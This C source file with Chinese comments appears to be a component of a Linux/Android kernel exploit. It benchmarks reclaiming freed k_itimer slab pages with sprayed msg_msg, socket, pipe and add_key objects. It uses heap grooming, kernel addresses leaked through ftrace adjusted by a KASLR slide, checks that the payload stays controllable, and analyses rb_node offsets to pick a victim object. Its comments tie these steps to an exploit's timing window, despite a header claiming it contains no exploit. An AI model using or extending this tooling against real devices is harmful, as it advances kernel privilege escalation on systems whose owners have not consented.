/*
 * reclaim.c -- order-1 页回收载体 + 命中率 bench
 *
 * 【不含任何漏洞利用。】只做正常的 socket/pipe/msg 分配释放，测量
 * “被释放的 k_itimer slab 页能否被我们重新拿到”。跑它不会死机。
 *
 * 为什么必须测
 * ------------
 *   posix_timers_cache slab 是 order-1（8KB / 31 × 264B）。
 *   若载体实际分配的是 order-2 (16KB) 或 order-3 (32KB)，
 *   就永远抢不到 8KB 的 slab 页，整条链断掉。
 *
 * 实测（miro / 6.6.118）：
 *   unix-dgram 写 8192  -> order:0=4445 1=90 2=2177 3=248
 *   => unix 路径主要走 order-2，不是 order-1。必须换载体。
 *
 * 载体选择
 * --------
 *   4  msg-8k  msgsnd 8192 字节。第二个 msg_msgseg 走 kmalloc-8192，
 *              而 kmalloc-8192 就是 order-1 —— 结构上必然产生 order-1。
 *              计算方法：DATALEN_MSG = 4096-48 = 4048；
 *              剩余 4144 字节 -> msg_msgseg 取 min(4144, 4088) = 4088
 *              -> kmalloc-8192 (order-1)。✔
 *
 * 设计要点
 * --------
 *   · msg 载体共用一个队列，避免 2048 个 msgget 撞 msgmni。
 *   · 载体没要到的部分用 socket 时会撞 RLIMIT_NOFILE（每载体 2 个 fd），
 *     所以按上限截断并明确报告，不再 break。
 *   · 每轮都重新报告 timer 创建结果，便于定位 r1/r2 失败原因。
 */

#include "miro.h"

#include <fcntl.h>
#include <sys/ipc.h>
#include <sys/mman.h>
#include <sys/msg.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/time.h>
#include <sys/un.h>
#include <sys/wait.h>

/* ------------------------------------------------------------------ 载体 */

enum {
	CAR_UNIX_STREAM = 1,
	CAR_UNIX_DGRAM,
	CAR_PIPE,
	CAR_MSG_8K,
	CAR_MSG_16K,
};

#define MSG_DATA_MAX 16384

struct carrier {
	int type;
	int fd_a;
	int fd_b;
	void *buf;
	size_t len;
};

/* msg 载体共用的队列 */
struct msg_holder {
	int qid;
	int sent;
	int failed;
	int last_errno;
};

static const char *carrier_name(int t)
{
	switch (t) {
	case CAR_UNIX_STREAM:
		return "unix-stream";
	case CAR_UNIX_DGRAM:
		return "unix-dgram";
	case CAR_PIPE:
		return "pipe";
	case CAR_MSG_8K:
		return "msg-8k";
	case CAR_MSG_16K:
		return "msg-16k";
	default:
		return "?";
	}
}

static void raise_nofile(void)
{
	struct rlimit rl;

	if (getrlimit(RLIMIT_NOFILE, &rl) == 0) {
		rl.rlim_cur = rl.rlim_max;
		(void)setrlimit(RLIMIT_NOFILE, &rl);
	}
}

/*
 * SO_SNDBUF 绝不能压到小于 len 然后做 blocking write —— 会永久阻塞。
 * 这里放大到 1MB，保证一次 write 完成。
 */
static int alloc_sockpair(struct carrier *c, int type_k, size_t len)
{
	int sv[2];
	int sndbuf = 1 << 20;

	if (socketpair(AF_UNIX, type_k, 0, sv))
		return -errno;

	(void)setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf,
			 sizeof(sndbuf));
	(void)setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &sndbuf,
			 sizeof(sndbuf));

	if (write(sv[0], c->buf, len) != (ssize_t)len) {
		int err = -errno;

		close(sv[0]);
		close(sv[1]);
		return err;
	}
	c->fd_a = sv[0];
	c->fd_b = sv[1];
	return 0;
}

/* 非 msg 类载体 */
static int carrier_alloc_fd(struct carrier *c, int type, size_t len)
{
	memset(c, 0, sizeof(*c));
	c->type = type;
	c->len = len;
	c->fd_a = c->fd_b = -1;

	c->buf = mmap(NULL, 64 * 1024, PROT_READ | PROT_WRITE,
		      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
	if (c->buf == MAP_FAILED) {
		c->buf = NULL;
		return -ENOMEM;
	}
	memset(c->buf, 0x41 + (type & 0x7), len);

	switch (type) {
	case CAR_UNIX_STREAM:
		return alloc_sockpair(c, SOCK_STREAM, len);
	case CAR_UNIX_DGRAM:
		return alloc_sockpair(c, SOCK_DGRAM, len);
	case CAR_PIPE: {
		int p[2];

		if (pipe(p))
			return -errno;
		if (write(p[1], c->buf, len) != (ssize_t)len) {
			int err = -errno;

			close(p[0]);
			close(p[1]);
			return err;
		}
		c->fd_a = p[0];
		c->fd_b = p[1];
		return 0;
	}
	default:
		return -EINVAL;
	}
}

static void carrier_free_fd(struct carrier *c)
{
	if (c->fd_a >= 0)
		close(c->fd_a);
	if (c->fd_b >= 0)
		close(c->fd_b);
	if (c->buf)
		munmap(c->buf, 64 * 1024);
	memset(c, 0, sizeof(*c));
	c->fd_a = c->fd_b = -1;
}

/*
 * 往同一个队列发 n 条 size 字节的消息。
 * msgsz > 4048 时内核会额外分配 msg_msgseg，走 kmalloc-8192。
 *
 * 返回 0 = 至少发出一条（out_ok 给出条数）；负 = 连队列都没建起来。
 */
static int msg_fill(struct msg_holder *mh, int n, size_t size,
		    size_t *out_ok, int *out_errno)
{
	static struct {
		long mtype;
		char data[MSG_DATA_MAX];
	} msg;
	int ok = 0, i;

	*out_ok = 0;
	*out_errno = 0;

	if (mh->qid < 0) {
		mh->qid = msgget(IPC_PRIVATE, 0600 | IPC_CREAT);
		if (mh->qid < 0) {
			int e = errno;

			mh->failed++;
			mh->last_errno = e;
			*out_errno = e;
			return -e;
		}
	}

	msg.mtype = 1;
	memset(msg.data, 0x4d, size);

	for (i = 0; i < n; i++) {
		if (msgsnd(mh->qid, &msg, size, IPC_NOWAIT)) {
			mh->failed++;
			mh->last_errno = errno;
			*out_errno = errno;
			break;
		}
		ok++;
	}
	mh->sent += ok;
	*out_ok = (size_t)ok;
	return ok > 0 ? 0 : -1;
}

/* ------------------------------------------------------------------ 集合工具 */

#define MAX_ORDERS 8

struct pfn_set {
	uint64_t *v;
	size_t n;
	size_t cap;
};

static int pfn_set_add(struct pfn_set *s, uint64_t pfn)
{
	if (s->n >= s->cap)
		return -ENOSPC;
	s->v[s->n++] = pfn;
	return 0;
}

static int pfn_cmp(const void *a, const void *b)
{
	uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;

	return (x > y) - (x < y);
}

static void pfn_set_sort(struct pfn_set *s)
{
	qsort(s->v, s->n, sizeof(uint64_t), pfn_cmp);
}

static int pfn_set_has(const struct pfn_set *s, uint64_t pfn)
{
	size_t lo = 0, hi = s->n;

	while (lo < hi) {
		size_t mid = (lo + hi) / 2;

		if (s->v[mid] == pfn)
			return 1;
		if (s->v[mid] < pfn)
			lo = mid + 1;
		else
			hi = mid;
	}
	return 0;
}

/*
 * 排序 + 去重。返回去重后的个数。
 *
 * 为什么必要：512 个 timer 对象只分布在 ~17 个 slab 里，
 * 若拿 512 个对象 pfn（大量重复）当分母，命中率会完全失真。
 */
static size_t pfn_set_dedup(struct pfn_set *s)
{
	size_t i, w = 0;

	if (s->n == 0)
		return 0;
	pfn_set_sort(s);
	for (i = 1; i < s->n; i++) {
		if (s->v[i] != s->v[w])
			s->v[++w] = s->v[i];
	}
	s->n = w + 1;
	return s->n;
}

/* ------------------------------------------------------------------ 页统计（文本 trace） */

struct page_hist {
	struct pfn_set by_order[MAX_ORDERS];
	unsigned counts[MAX_ORDERS];
};

static void hist_init(struct page_hist *h)
{
	int i;

	memset(h, 0, sizeof(*h));
	for (i = 0; i < MAX_ORDERS; i++) {
		h->by_order[i].cap = 8192;
		h->by_order[i].v = calloc(h->by_order[i].cap,
					  sizeof(uint64_t));
	}
}

static void hist_fini(struct page_hist *h)
{
	int i;

	for (i = 0; i < MAX_ORDERS; i++)
		free(h->by_order[i].v);
}

/*
 * 解析 /trace 里的 mm_page_alloc 行。
 * 文本格式：... mm_page_alloc: page=0x... pfn=0x12345 order=1 ...
 * pfn / order 都是整数，不是 %p，不会被打哈希，可安全读取。
 */
static int hist_collect(struct page_hist *h)
{
	FILE *f = fopen(MIRO_TRACE_ROOT "/trace", "r");
	char line[512];
	int lines = 0;

	if (!f)
		return -errno;

	while (fgets(line, sizeof(line), f)) {
		char *pp, *po;
		uint64_t pfn;
		unsigned order;

		if (!strstr(line, "mm_page_alloc:"))
			continue;
		pp = strstr(line, "pfn=");
		po = strstr(line, "order=");
		if (!pp || !po)
			continue;

		pfn = strtoull(pp + 4, NULL, 0);
		order = (unsigned)strtoul(po + 6, NULL, 10);
		if (pfn == 0 || pfn == UINT64_MAX)
			continue;

		if (order < MAX_ORDERS) {
			h->counts[order]++;
			(void)pfn_set_add(&h->by_order[order], pfn);
		}
		lines++;
	}
	fclose(f);

	for (int i = 0; i < MAX_ORDERS; i++)
		pfn_set_sort(&h->by_order[i]);
	return lines;
}

/* ------------------------------------------------------------------ 单轮 */

struct round_res {
	unsigned order1_pages;
	unsigned overlap;
	int timers_made;
	int timer_errno;
};

static int bench_round(uint64_t slide, int ntimers, int ncar, int ctype,
		       int round, size_t clen, int groom, int delay_us,
		       struct round_res *res)
{
	struct pfn_set slab_pfns = { 0 };
	struct page_hist hist;
	struct msg_holder mh = { .qid = -1 };
	uint64_t *kva = NULL;
	uint8_t *raw = NULL;
	timer_t *ids = NULL;
	struct carrier *cars = NULL;
	struct sigevent ev;
	ssize_t got = 0;
	int cpu;
	int made = 0, i, n = 0, rc = 0;
	int alloc_fail = 0, alloc_errno = 0;
	unsigned overlap = 0;

	memset(res, 0, sizeof(*res));
	memset(&hist, 0, sizeof(hist));

	kva = calloc((size_t)ntimers, sizeof(uint64_t));
	ids = calloc((size_t)ntimers, sizeof(timer_t));
	slab_pfns.cap = (size_t)ntimers + 64;
	slab_pfns.v = calloc(slab_pfns.cap, sizeof(uint64_t));
	if (!kva || !ids || !slab_pfns.v) {
		ERR("内存不足");
		goto out;
	}

	/*
	 * pcp_drain（在创建 timer 前占大量内存）实测有害：
	 * 它只增加内存压力与碎片，使后续 order-1 请求改从新拆分的连续块取，
	 * 绕开了刚释放的 slab 页，结果 0/67。已弃用。
	 *
	 * 改用 groom：先预分配一批载体再全释放，把它们的页垫到 buddy 队头，
	 * 让随后创建的 timer slab 落在【同一批物理页】上，
	 * 这样删除 timer 后再分配载体就能确定性地抢回来。
	 */
	if (groom) {
		struct carrier *g = calloc((size_t)ncar, sizeof(*g));
		int gmade = 0;

		if (g) {
			for (i = 0; i < ncar; i++) {
				if (carrier_alloc_fd(&g[i], ctype, clen))
					break;
				gmade++;
			}
			for (i = 0; i < ncar; i++)
				carrier_free_fd(&g[i]);
			free(g);
			LOG("[r%d] groom: 预分配 %d 个载体并全部释放", round,
			    gmade);
			usleep(50000);
		}
	}

	/* --- 1. 建 timer 并泄漏 pfn --- */
	/* 先彻底清掉历史残留，否则 disable_event 会让事件一开就被关 */
	trigger_purge("kmem", "kmem_cache_alloc");
	trigger_purge("kmem", "mm_page_alloc");
	trigger_purge("khl", "slide");
	(void)tracing_set(0);
	{
		int brc = buffer_set_kb(8192);

		if (brc)
			LOG("[r%d] buffer_size_kb 设置失败 %d (%s)", round, brc,
			    strerror(-brc));
	}
	if (ev_arm("kmem", "kmem_cache_alloc")) {
		ERR("[r%d] 无法打开 kmem_cache_alloc", round);
		goto out;
	}
	(void)tracing_set(0);
	(void)trace_clear();
	(void)tracing_set(1);

	/*
	 * 必须绑核后才建 timer：记录只落在进程实际运行的 CPU 上，
	 * 读错核就是 raw=0 / raw=4096（空缓冲）。重启后进程可能落在任何核。
	 */
	cpu = pin_any_cpu();
	if (cpu < 0)
		LOG("[r%d] 绑核失败，将扫所有 CPU", round);
	else
		LOG("[r%d] pinned to cpu%d", round, cpu);

	memset(&ev, 0, sizeof(ev));
	ev.sigev_notify = SIGEV_NONE;
	for (i = 0; i < ntimers; i++) {
		if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev, &ids[i])) {
			res->timer_errno = errno;
			break;
		}
		made++;
	}
	res->timers_made = made;
	(void)tracing_set(0);

	if (made == 0) {
		ERR("[r%d] timer_create 全部失败 errno=%d", round,
		    res->timer_errno);
		ev_disarm("kmem", "kmem_cache_alloc");
		goto out;
	}

	if (cpu >= 0 && made > 0)
		got = raw_read_cpu(cpu, &raw, 16U << 20);
	ev_disarm("kmem", "kmem_cache_alloc");

	{
		uint64_t site = MIRO_LINK_TIMER + slide;
		struct raw_scan_stat st;

		memset(&st, 0, sizeof(st));

		if (got > 0)
			n = raw_scan_kmem_alloc(raw, (size_t)got, site, kva,
						made, &st);

		/* 单核 0 命中就扫所有核（空的 CPU 会阻塞 2s，所以只作保底） */
		if (n == 0) {
			free(raw);
			raw = NULL;
			if (made > 0)
				LOG("[r%d] 单核 raw=%zd 无命中，改扫所有 CPU",
				    round, got);
			n = raw_scan_all_cpus(site, kva, made, &st);
		}

		for (i = 0; i < n; i++)
			(void)pfn_set_add(&slab_pfns,
					  ((kva[i] - MIRO_LINEAR_BASE) >> 12) &
					  ~(uint64_t)1);
		/*
		 * 折成 slab 基址并去重。512 个对象分布在 ~17 个 8KB slab 里，
		 * 不去重的话分母是 512，命中率会严重失真。
		 */
		{
			size_t uniq = pfn_set_dedup(&slab_pfns);

			LOG("[r%d] timers=%d (errno=%d) raw=%zd matched=%d "
			    "align_bad=%u  unique_slabs=%zu",
			    round, made, res->timer_errno, got, n, st.align_bad,
			    uniq);
		}
		if (n == 0) {
			ERR("[r%d] 没匹配到 k_itimer", round);
			goto out;
		}
	}

	/* --- 2. 全删，等 SLUB + RCU 回收 --- */
	for (i = 0; i < made; i++)
		timer_delete(ids[i]);
	free(ids);
	ids = NULL;
	made = 0;

	/* k_itimer_rcu_free 是 RCU 回调，要给 grace period。
	 * delay_us = 0 表示不等，直接抢页（模拟 exploit 的微秒级窗口）。
	 * 扫描 delay_us 可以看到回收率如何随时序压缩而衰减。
	 */
	if (delay_us > 0)
		usleep((useconds_t)delay_us);

	/* --- 3. 载体抢页 --- */
	cars = calloc((size_t)ncar, sizeof(*cars));
	if (!cars)
		goto out;

	if (ev_arm("kmem", "mm_page_alloc")) {
		ERR("[r%d] 无法打开 mm_page_alloc", round);
		goto out;
	}
	(void)tracing_set(0);
	(void)trace_clear();
	(void)tracing_set(1);

	if (ctype == CAR_MSG_8K || ctype == CAR_MSG_16K) {
		size_t ok = 0;
		size_t sz = (ctype == CAR_MSG_8K) ? 8192 : 16384;
		int merr = 0;
		int frc;

		frc = msg_fill(&mh, ncar, sz, &ok, &merr);
		i = (int)ok;
		if (frc < 0 || mh.failed)
			LOG("[r%d] msgsnd 失败: 已发 %zu 条, errno=%d (%s)",
			    round, ok, merr, strerror(merr));
	} else {
		for (i = 0; i < ncar; i++) {
			int e = carrier_alloc_fd(&cars[i], ctype, clen);

			if (e) {
				alloc_fail++;
				alloc_errno = e;
				break;
			}
		}
	}
	(void)tracing_set(0);

	hist_init(&hist);
	(void)hist_collect(&hist);
	ev_disarm("kmem", "mm_page_alloc");

	{
		int ord = MIRO_KITIMER_SLAB_ORDER;
		struct pfn_set *ps = &hist.by_order[ord];
		size_t uniq_alloc = pfn_set_dedup(ps);
		size_t slabs = slab_pfns.n;

		for (size_t k = 0; k < ps->n; k++) {
			if (pfn_set_has(&slab_pfns, ps->v[k]))
				overlap++;
		}

		LOG("[r%d] carrier=%-12s len=%zu alloc=%d%s  "
		    "order:0=%u 1=%u 2=%u 3=%u",
		    round, carrier_name(ctype), clen, i,
		    alloc_fail ? "(aborted)" : "", hist.counts[0],
		    hist.counts[1], hist.counts[2], hist.counts[3]);
		if (alloc_fail)
			LOG("[r%d] 载体分配失败 errno=%d (%s)", round,
			    alloc_errno, strerror(-alloc_errno));

		LOG("[r%d] released_slabs=%zu  order1_alloc=%zu  "
		    "reclaimed_slabs=%u",
		    round, slabs, uniq_alloc, overlap);
		if (slabs)
			LOG("[r%d] slab 回收率 = %u/%zu = %.1f%%", round,
			    overlap, slabs,
			    100.0 * (double)overlap / (double)slabs);

		res->order1_pages = (unsigned)uniq_alloc;
		res->overlap = (unsigned)overlap;
	}

	rc = overlap > 0;

out:
	/*
	 * Antes dejaba buffer=7KB aquí también (mismo footgun). Ahora
	 * buffer_set_kb ya guardó el original en su primera llamada,
	 * así que restauramos ése en vez de 7.
	 */
	(void)tracing_set(0);
	(void)rss_enable(0);
	(void)buffer_set_kb(4096);
	hist_fini(&hist);
	if (ids) {
		for (i = 0; i < made; i++)
			timer_delete(ids[i]);
		free(ids);
	}
	if (cars) {
		for (i = 0; i < ncar; i++)
			carrier_free_fd(&cars[i]);
		free(cars);
	}
	if (mh.qid >= 0)
		(void)msgctl(mh.qid, IPC_RMID, NULL);
	free(kva);
	free(raw);
	free(slab_pfns.v);
	return rc;
}

/* 打印 posix_timers_cache 的 slab 状态，用于观察空 slab 是否被 SLUB 扣住 */
void slab_probe(void)
{
	FILE *f = fopen("/proc/slabinfo", "r");
	char line[512];

	if (!f) {
		LOG("/proc/slabinfo 不可读 errno=%d", errno);
		return;
	}
	LOG("%-20s %8s %8s %8s %6s %6s", "cache", "active", "total",
	    "objsize", "objs/s", "slabs");
	while (fgets(line, sizeof(line), f)) {
		char name[64];
		unsigned long active, total, objsize, objs_per_slab,
			pages_per_slab, slabs;

		if (sscanf(line, "%63s %lu %lu %lu %lu %lu", name, &active,
			   &total, &objsize, &objs_per_slab,
			   &pages_per_slab) != 6)
			continue;
		if (strncmp(name, "posix_timers_cache", 18) &&
		    strncmp(name, "task_struct", 11) &&
		    strncmp(name, "cred_jar", 8) &&
		    strncmp(name, "kmalloc-8k", 10) &&
		    strncmp(name, "kmalloc-16", 10))
			continue;
		slabs = objs_per_slab ? total / objs_per_slab : 0;
		LOG("%-20s %8lu %8lu %8lu %6lu %6lu", name, active, total,
		    objsize, objs_per_slab, slabs);
	}
	fclose(f);

	LOG("");
	LOG("关注 posix_timers_cache：total - active = 空（inactive）对象数。");
	LOG("objs/s=31 表示 order-1（8KB）的 slab。");
	LOG("若跑完 bench 后 total 不降，说明空 slab 被 SLUB partial 链扣住，");
	LOG("不会返回 buddy，这也解释了“只有第一次 bench 能高回收率”。");
}

/* ------------------------------------------------------------------ 载体内容验证 */

/*
 * 验证载体内容可控性与偏移可行性。零风险。
 *
 * 验证三件事：
 *   1. 8000 字节 payload 能不能完整写入、完整读回、逐字节不变；
 *   2. 能否在任意指定偏移写入（这决定 rb_node 能不能落户）；
 *   3. 给定 victim 地址，它的 rb_node 偏移是否在 payload 覆盖范围内。
 *
 * 为什么第 3 项重要：
 *   payload 只有 len 字节（要留在 order-1 就必须 len <= 8000），
 *   而 k_itimer 对象偏移是 264 的倍数，最大 7920：
 *       7920 + 0x78(node_off) = 8040 > 8000
 *   所以 31 个对象里最后那个的 rb_node 我们根本碰不到，
 *   必须选 victim 时避开它。
 */
int carrier_test(uint64_t slide, int ncar, size_t clen)
{
	enum { MARK_OFF = 0x0E78, MARK_LEN = 32 };
	uint8_t *want = NULL, *got = NULL;
	struct carrier *cars = NULL;
	int made = 0, i, rc = 1;
	int mismatch = -1;

	LOG("=== carrier 内容验证 ===");
	LOG("carriers=%d len=%zu mark_off=0x%X", ncar, clen, MARK_OFF);

	if (clen <= MARK_OFF + MARK_LEN) {
		ERR("len=%zu 太小，装不下 mark", clen);
		return 1;
	}

	want = malloc(clen);
	got = malloc(clen);
	cars = calloc((size_t)ncar, sizeof(*cars));
	if (!want || !got || !cars)
		goto out;

	/* 构造期望内容：全 0x41，在 MARK_OFF 处放递增字节 */
	memset(want, 0x41, clen);
	for (i = 0; i < MARK_LEN; i++)
		want[MARK_OFF + i] = (uint8_t)(0xA0 + i);

	for (i = 0; i < ncar; i++) {
		int e;

		memset(&cars[i], 0, sizeof(cars[i]));
		cars[i].fd_a = cars[i].fd_b = -1;
		cars[i].buf = mmap(NULL, 64 * 1024, PROT_READ | PROT_WRITE,
				   MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (cars[i].buf == MAP_FAILED) {
			cars[i].buf = NULL;
			break;
		}
		memcpy(cars[i].buf, want, clen);
		e = alloc_sockpair(&cars[i], SOCK_STREAM, clen);
		if (e) {
			ERR("第 %d 个载体分配失败 %d (%s)", i, e, strerror(-e));
			break;
		}
		made++;
	}
	LOG("已分配 %d 个载体", made);
	if (made == 0)
		goto out;

	/* 从对端读回第一个载体，逐字节比对 */
	{
		size_t total = 0;
		struct timeval tv = { .tv_sec = 2, .tv_usec = 0 };

		(void)setsockopt(cars[0].fd_b, SOL_SOCKET, SO_RCVTIMEO, &tv,
				 sizeof(tv));
		while (total < clen) {
			ssize_t n = read(cars[0].fd_b, got + total, clen - total);

			if (n <= 0)
				break;
			total += (size_t)n;
		}
		LOG("读回 %zu / %zu 字节", total, clen);
		if (total != clen) {
			ERR("读回字节数不符");
			goto out;
		}
		for (size_t k = 0; k < clen; k++) {
			if (got[k] != want[k]) {
				mismatch = (int)k;
				break;
			}
		}
	}

	if (mismatch >= 0) {
		ERR("内容不一致，首个差异在偏移 0x%X (want=0x%02x got=0x%02x)",
		    mismatch, want[mismatch], got[mismatch]);
		goto out;
	}

	LOG("✔ payload 完整可控：%zu 字节逐字节一致，MARK_OFF=0x%X 处的标记保留",
	    clen, MARK_OFF);

	/* 偏移可行性分析 */
	LOG("");
	LOG("--- rb_node 偏移分析 ---");
	{
		int bad = 0;
		int max_off = (int)clen - 24;

		for (i = 0; i < (int)MIRO_KITIMER_SLAB_OBJS; i++) {
			int obj_off = i * (int)MIRO_KITIMER_BYTES;
			int node = obj_off + (int)MIRO_KITIMER_NODE;

			if (node > max_off) {
				LOG("  obj[%2d] off=%5d node=%5d  ✗ 超出 payload",
				    i, obj_off, node);
				bad++;
			}
		}
		LOG("  共 %d/%u 个对象无法控制 rb_node（应避开这些索引）",
		    bad, MIRO_KITIMER_SLAB_OBJS);
		LOG("  payload 覆盖偏移 [0, %zu)，rb_node 需落在 [0, %d]",
		    clen, max_off);
	}

	rc = 0;

out:
	if (cars) {
		for (i = 0; i < made; i++)
			carrier_free_fd(&cars[i]);
		free(cars);
	}
	free(want);
	free(got);
	(void)slide;
	return rc;
}

/* ------------------------------------------------------------------ 载体探测 */

/*
 * 探测本进程能用的 order-1 页载体。
 *
 * Android 上 shell 域常被 SELinux 禁掉 SysV IPC（msgget 返回 EACCES/EPERM），
 * 也可能被 kernel.msgmni / msgmax 限制。这里逐个试并报 errno。
 */
int ipc_probe(void)
{
	static struct {
		long mtype;
		char data[MSG_DATA_MAX];
	} msg;
	int qid;
	int i;
	int ok = 0;

	LOG("=== order-1 载体可用性 ===");

	errno = 0;
	qid = msgget(IPC_PRIVATE, 0600 | IPC_CREAT);
	LOG("msgget           : %s (errno=%d %s)", qid >= 0 ? "OK" : "FAIL",
	    errno, qid >= 0 ? "-" : strerror(errno));

	if (qid >= 0) {
		static const size_t sizes[] = { 1024, 4048, 8064, 8192, 16384 };

		msg.mtype = 1;
		for (i = 0; i < (int)(sizeof(sizes) / sizeof(sizes[0])); i++) {
			memset(msg.data, 0x4d, sizes[i]);
			errno = 0;
			if (msgsnd(qid, &msg, sizes[i], IPC_NOWAIT)) {
				LOG("msgsnd %6zu    : FAIL errno=%d (%s)",
				    sizes[i], errno, strerror(errno));
			} else {
				LOG("msgsnd %6zu    : OK", sizes[i]);
				if (sizes[i] == 8192)
					ok = 1;
			}
		}
		(void)msgctl(qid, IPC_RMID, NULL);
	} else {
		LOG("  -> shell 域很可能被 SELinux 禁了 SysV IPC");
	}

	{
		int sv[2];

		errno = 0;
		if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv)) {
			LOG("socketpair dgram : FAIL errno=%d (%s)", errno,
			    strerror(errno));
		} else {
			LOG("socketpair dgram : OK");
			close(sv[0]);
			close(sv[1]);
		}
	}

	/*
	 * add_key："user" 类型走 user_preparse() 里的
	 *   kmalloc(sizeof(struct user_key_payload) + datalen)
	 * 24 + 5000 = 5024 -> kmalloc-8192 (order-1)，内容完全可控。
	 * 但 uid 2000 的 key quota 只有 20000 字节（KEYQUOTA_MAX_BYTES），
	 * 所以只能存两个。这里只探测可用性。
	 */
	{
		long kr;

		errno = 0;
		kr = syscall(217 /* __NR_add_key */, "user", "khprobe",
			     msg.data, (size_t)5000,
			     (unsigned long)-2 /* KEY_SPEC_PROCESS_KEYRING */);
		if (kr < 0)
			LOG("add_key               : FAIL errno=%d (%s)", errno,
			    strerror(errno));
		else
			LOG("add_key(5000B)        : OK (serial=%ld)", kr);
	}

	LOG("");
	LOG("msg-8k 载体需要 msgsnd 8192 成功：%s", ok ? "可用" : "不可用");
	return ok;
}

/* ------------------------------------------------------------------ bench */

int bench_reclaim(uint64_t slide, int ntimers, int ncar, int ctype, int rounds,
		  size_t clen, int groom, int delay_us)
{
	unsigned total_o1 = 0, total_ov = 0;
	int hits = 0, r;
	int best = -1;

	g_slide = slide;
	raise_nofile();

	LOG("=== reclaim bench ===");
	LOG("carrier=%s(%d) len=%zu timers=%d carriers=%d rounds=%d "
	    "groom=%d delay=%dus",
	    carrier_name(ctype), ctype, clen, ntimers, ncar, rounds, groom,
	    delay_us);
	trigger_dump();

	for (r = 0; r < rounds; r++) {
		struct round_res res;

		if (bench_round(slide, ntimers, ncar, ctype, r, clen, groom,
				delay_us, &res))
			hits++;
		total_o1 += res.order1_pages;
		total_ov += res.overlap;
		if ((int)res.overlap > best)
			best = (int)res.overlap;
		usleep(200000);
	}

	LOG("");
	LOG("=== summary ===");
	LOG("  rounds with overlap : %d/%d", hits, rounds);
	LOG("  total order-1 alloc : %u", total_o1);
	LOG("  total reclaimed     : %u", total_ov);
	LOG("  best round          : %d slabs reclaimed", best);

	if (hits > 0) {
		LOG("");
		LOG("  ★ reclaim 成立");
		LOG("    每轮分母是 slab 数（~67），不是 order-1 页数（~2300）。");
		LOG("    exploit 只需命中 1 个 slab，所以看 best round 即可。");
		return 0;
	}

	LOG("");
	LOG("  未命中，判断依据：");
	LOG("  · order1_pages 为 0    -> 该载体不分配 order-1，换 4 (msg-8k)");
	LOG("  · order1>0 但 overlap=0 -> 抢到了别人的页，调时序或加载体");
	LOG("  · order2/3 很大        -> 该路径走更高阶，放弃此载体");
	return 1;
}
